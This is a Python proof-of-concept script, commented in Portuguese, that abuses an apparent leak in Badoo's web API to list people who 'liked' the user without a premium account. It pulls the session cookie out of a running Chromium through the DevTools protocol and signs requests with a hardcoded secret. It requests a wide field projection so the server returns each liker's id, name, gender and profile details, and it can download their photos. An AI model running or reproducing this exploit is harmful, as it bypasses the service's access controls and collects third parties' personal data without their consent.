#!/usr/bin/env python3
"""Folder 6 ("Curtiu você") SEM premium — prova de conceito, SÓ LEITURA.

Demonstra o achado documentado em `../commands/SERVER_GET_USER_LIST.md#folder-6-liked-you`:
sem premium, o servidor vaza o id, o 1º nome (título do álbum) e o perfil textual
quase completo (`profile_fields`/tags) de quem te curtiu. A FOTO, porém, vem
CENSURADA server-side (resolução efetiva ~1/4); o rosto limpo não é entregue.

Diferente de `mwebapi_client.py` (que precisa de BADOO_SESSION no ambiente), este
pega o cookie de sessão **decifrado** direto do Chromium logado via CDP, então não
há segredo no código nem no ambiente. Pré-requisito: o Chromium do projeto aberto
com `--remote-debugging-port=9222` (ver `capture_mwebapi.py`).

Uso:
    python liked_you.py                 # lista id/nome/URL de cada liker
    python liked_you.py --download DIR  # além disso, baixa as fotos em DIR
    python liked_you.py --cdp http://127.0.0.1:9222 --host usc1.badoo.com

Dependências: requests, websocket-client. Nenhum dado pessoal é gravado no
repositório; as fotos (--download) vão para DIR, fora da árvore do projeto.
"""
import argparse, base64, hashlib, json, re, sys
import requests
from websocket import create_connection

SECRET = "whitetelevisionbulbelectionroofhorseflying"  # ver ../x-pingback.md
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36")


def session_cookie(cdp):
    """Cookie `session` decifrado, lido do Chromium via CDP (Storage.getCookies)."""
    ver = requests.get(f"{cdp}/json/version", timeout=5).json()
    ws = create_connection(ver["webSocketDebuggerUrl"], timeout=10, suppress_origin=True)
    try:
        ws.send(json.dumps({"id": 1, "method": "Storage.getCookies"}))
        while True:
            msg = json.loads(ws.recv())
            if msg.get("id") == 1:
                break
    finally:
        ws.close()
    for c in msg["result"]["cookies"]:
        if c["name"] == "session" and "badoo" in c.get("domain", ""):
            return c["value"]
    raise SystemExit("cookie `session` do badoo não encontrado no Chromium")


def numeric_id(token):
    """O id numérico vem em TEXTO PLANO dentro do token (ver ../enums.md#user-id-token)."""
    try:
        raw = base64.urlsafe_b64decode(token[1:] + "=" * (-(len(token) - 1) % 4))
    except Exception:
        return None
    m = re.search(rb"\d{5,}", raw)
    return m.group().decode() if m else None


def get_liked_you(session, host):
    body_obj = {"$gpb": "badoo.bma.BadooMessage", "body": [{"message_type": 245,
        "server_get_user_list": {"$gpb": "badoo.bma.ServerGetUserList",
            "folder_id": 6, "source": 3, "preferred_count": 50, "offset": 0,
            "user_field_filter": {"$gpb": "badoo.bma.UserFieldFilter",
                # projeção ampla: faz o servidor vazar profile_fields (tags/bio), gender etc.
                "projection": [200, 210, 230, 220, 290, 330, 340, 370, 420, 431, 432,
                               460, 470, 490, 541, 545, 550, 610, 660, 670, 730, 750, 1110, 560],
                "system_badges": [6],
                "request_albums": [{"$gpb": "badoo.bma.ServerGetAlbum", "album_type": 2}],
                "request_interests": {"$gpb": "badoo.bma.ServerInterestsGet", "limit": 500},
                "profile_photo_request": {"$gpb": "badoo.bma.PhotoRequest", "return_large_url": True}}}}],
        "message_id": 3, "message_type": 245, "version": 1, "is_background": False}
    body = json.dumps(body_obj, separators=(",", ":"), ensure_ascii=False)
    headers = {"Content-Type": "application/json",
               "X-Pingback": hashlib.md5((body + SECRET).encode()).hexdigest(),
               "X-Use-Session-Cookie": "1", "X-Message-type": "245",
               "X-User-Agent": UA, "User-Agent": UA, "Origin": f"https://{host}"}
    r = requests.post(f"https://{host}/mwebapi.phtml?SERVER_GET_USER_LIST",
                      data=body.encode(), headers=headers,
                      cookies={"session": session}, timeout=30)
    return r.json()


def likers(resp):
    for b in resp.get("body", []):
        cul = b.get("client_user_list")
        if not cul:
            continue
        for s in cul.get("section", []):
            for u in s.get("users", []):
                album_name = next((a.get("name") for a in u.get("albums", []) if a.get("name")), None)
                name = (album_name or "").replace("Photos of ", "").strip() or None
                fields = {f.get("name"): f.get("display_value")
                          for f in u.get("profile_fields", []) if f.get("name")}
                yield {
                    "numeric_id": numeric_id(u.get("user_id", "")),
                    "name": name,                       # vaza pelo título do álbum
                    "gender": u.get("gender"),
                    "their_vote": u.get("their_vote"),
                    "profile_fields": fields,            # tags/bio (localização, altura, etc.)
                    "photo_url": u.get("profile_photo", {}).get("large_url"),  # CENSURADA server-side
                }


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cdp", default="http://127.0.0.1:9222")
    ap.add_argument("--host", default="usc1.badoo.com")
    ap.add_argument("--download", metavar="DIR", help="baixa as fotos reais em DIR")
    a = ap.parse_args()
    session = session_cookie(a.cdp)
    data = list(likers(get_liked_you(session, a.host)))
    print(f"{len(data)} liker(s):")
    for i, p in enumerate(data):
        print(f"  [{i}] id={p['numeric_id']} name={p['name']!r} gender={p['gender']} vote={p['their_vote']}")
        for k, v in p["profile_fields"].items():
            if v:
                print(f"        {k}: {v}")
    if a.download and data:
        import os
        os.makedirs(a.download, exist_ok=True)
        for i, p in enumerate(data):
            if not p["photo_url"]:
                continue
            url = ("https:" + p["photo_url"]) if p["photo_url"].startswith("//") else p["photo_url"]
            img = requests.get(url, headers={"User-Agent": UA, "Referer": f"https://{a.host}/"}, timeout=20)
            fn = os.path.join(a.download, f"liker_{i}.jpg")
            with open(fn, "wb") as f:
                f.write(img.content)
            print(f"  -> {fn} ({len(img.content)//1024} KB)")


if __name__ == "__main__":
    main()
